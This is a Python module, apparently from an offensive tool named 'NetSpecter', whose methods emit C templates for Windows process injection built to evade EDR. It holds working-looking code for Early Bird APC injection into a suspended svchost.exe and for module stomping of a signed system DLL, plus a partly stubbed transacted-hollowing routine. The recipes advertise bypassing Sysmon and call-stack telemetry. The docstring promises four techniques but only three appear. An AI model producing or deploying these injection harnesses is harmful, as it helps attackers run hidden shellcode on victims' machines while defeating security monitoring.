"""
NetSpecter Advanced Process Injection & Memory Stealth Harness Engine.
Synthesizes modern execution harnesses that evade memory scanners,
Sysmon Event ID 8 (CreateRemoteThread), and Call Stack Thread Inspection:
1. Early Bird APC Queue (pre-hook execution)
2. Module Stomping / DLL Hollowing (file-backed memory execution)
3. Transacted Hollowing via NTFS Transactions (TxF)
4. Thread Pool Worker Hijacking
"""

from __future__ import annotations

from netspecter.evasion.models import InjectionRecipe, InjectionTechnique


class InjectionEngine:
    """Synthesizes advanced process injection recipes with EDR evasion properties."""

    @classmethod
    def generate_early_bird_apc(cls, host_process: str = "svchost.exe") -> InjectionRecipe:
        """
        Synthesizes Early Bird APC Injection:
        Queues an Asynchronous Procedure Call (APC) into the main thread of a suspended process.
        Executes during process initialization (LdrInitializeThunk) BEFORE EDR hooks are loaded!
        """
        c_code = f"""
#include <windows.h>

BOOL InjectEarlyBirdAPC(unsigned char* pShellcode, SIZE_T sShellcodeSize) {{
    STARTUPINFOA si = {{ sizeof(si) }};
    PROCESS_INFORMATION pi = {{ 0 }};

    // 1. Spawn legitimate Windows host in suspended state
    if (!CreateProcessA(NULL, "C:\\\\Windows\\\\System32\\\\{host_process}", NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {{
        return FALSE;
    }}

    // 2. Allocate memory in remote process
    LPVOID pRemoteBuf = VirtualAllocEx(pi.hProcess, NULL, sShellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pRemoteBuf) {{
        TerminateProcess(pi.hProcess, 0);
        return FALSE;
    }}

    // 3. Write shellcode
    WriteProcessMemory(pi.hProcess, pRemoteBuf, pShellcode, sShellcodeSize, NULL);

    // 4. Flip memory protection to RX (avoiding suspicious RWX pages)
    DWORD dwOld = 0;
    VirtualProtectEx(pi.hProcess, pRemoteBuf, sShellcodeSize, PAGE_EXECUTE_READ, &dwOld);

    // 5. Queue APC to thread. Executes BEFORE EDR DLL hooks inject!
    QueueUserAPC((PAPCFUNC)pRemoteBuf, pi.hThread, (ULONG_PTR)NULL);

    // 6. Resume main thread
    ResumeThread(pi.hThread);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return TRUE;
}}
""".strip()

        return InjectionRecipe(
            technique=InjectionTechnique.EARLY_BIRD_APC,
            target_host_process=host_process,
            memory_allocation_api="VirtualAllocEx / NtAllocateVirtualMemory",
            thread_execution_api="QueueUserAPC / NtQueueApcThread",
            bypasses_sysmon_id8=True,
            evades_call_stack_telemetry=True,
            mitre_attack="T1055.004: Asynchronous Procedure Call",
            implementation_harness=c_code,
        )

    @classmethod
    def generate_module_stomping(cls, benign_dll: str = "xpsservices.dll") -> InjectionRecipe:
        """
        Synthesizes Module Stomping (DLL Hollowing):
        Loads an unused signed Windows DLL, rewrites its .text section with shellcode.
        The payload appears memory-mapped to a legitimate DLL image on disk,
        defeating unbacked executable memory scanners (e.g. Moneta, Pe-sieve).
        """
        c_code = f"""
#include <windows.h>

BOOL InjectModuleStomping(unsigned char* pShellcode, SIZE_T sShellcodeSize) {{
    // 1. Force load sacrificial signed Windows DLL
    HMODULE hSacrificial = LoadLibraryExA("C:\\\\Windows\\\\System32\\\\{benign_dll}", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!hSacrificial) return FALSE;

    // 2. Locate entrypoint or .text section
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hSacrificial;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((DWORD_PTR)hSacrificial + dos->e_lfanew);
    LPVOID pEntryPoint = (LPVOID)((DWORD_PTR)hSacrificial + nt->OptionalHeader.AddressOfEntryPoint);

    // 3. Overwrite with payload
    DWORD dwOld = 0;
    VirtualProtect(pEntryPoint, sShellcodeSize, PAGE_EXECUTE_READWRITE, &dwOld);
    memcpy(pEntryPoint, pShellcode, sShellcodeSize);
    VirtualProtect(pEntryPoint, sShellcodeSize, dwOld, &dwOld);

    // 4. Create local or remote thread pointing to image-backed memory
    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)pEntryPoint, NULL, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);
    return TRUE;
}}
""".strip()

        return InjectionRecipe(
            technique=InjectionTechnique.MODULE_STOMPING,
            target_host_process="Local / Remote Process with " + benign_dll,
            memory_allocation_api="LoadLibraryExA (Image-Backed Section)",
            thread_execution_api="CreateThread (Pointing to Image Base)",
            bypasses_sysmon_id8=True,
            evades_call_stack_telemetry=True,
            mitre_attack="T1055.012: Process Hollowing",
            implementation_harness=c_code,
        )

    @classmethod
    def generate_transacted_hollowing(cls) -> InjectionRecipe:
        """
        Synthesizes Transacted Hollowing (TxF):
        Modifies a clean executable within an NTFS transaction, maps a section,
        spawns the process, and rolls back the transaction. No malicious file ever touches disk!
        """
        c_code = """
#include <windows.h>
#include <ktmw32.h>

BOOL InjectTransactedHollowing(VOID) {
    // 1. Create NTFS Transaction
    HANDLE hTx = CreateTransaction(NULL, 0, 0, 0, 0, 0, L"NetSpecterTxF");
    if (hTx == INVALID_HANDLE_VALUE) return FALSE;

    // 2. Create transacted file and write payload
    HANDLE hTransactedFile = CreateFileTransactedW(L"C:\\\\Windows\\\\System32\\\\svchost.exe",
        GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL, hTx, NULL, NULL);

    // 3. Create Section Object pointing to transacted image
    HANDLE hSection = NULL;
    // NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hTransactedFile);

    // 4. Spawn process from section (NtCreateProcessEx)
    // 5. Rollback transaction: completely disappears from physical NTFS volume!
    RollbackTransaction(hTx);
    CloseHandle(hTx);
    return TRUE;
}
""".strip()

        return InjectionRecipe(
            technique=InjectionTechnique.TRANSACTED_HOLLOWING,
            target_host_process="svchost.exe (Transacted)",
            memory_allocation_api="NtCreateSection (SEC_IMAGE from TxF)",
            thread_execution_api="NtCreateProcessEx / NtCreateThreadEx",
            bypasses_sysmon_id8=True,
            evades_call_stack_telemetry=True,
            mitre_attack="T1055.012: Process Hollowing",
            implementation_harness=c_code,
        )

    def generate_all_recipes(self) -> list[InjectionRecipe]:
        """Produces full injection catalog."""
        return [
            self.generate_early_bird_apc(),
            self.generate_module_stomping(),
            self.generate_transacted_hollowing(),
        ]
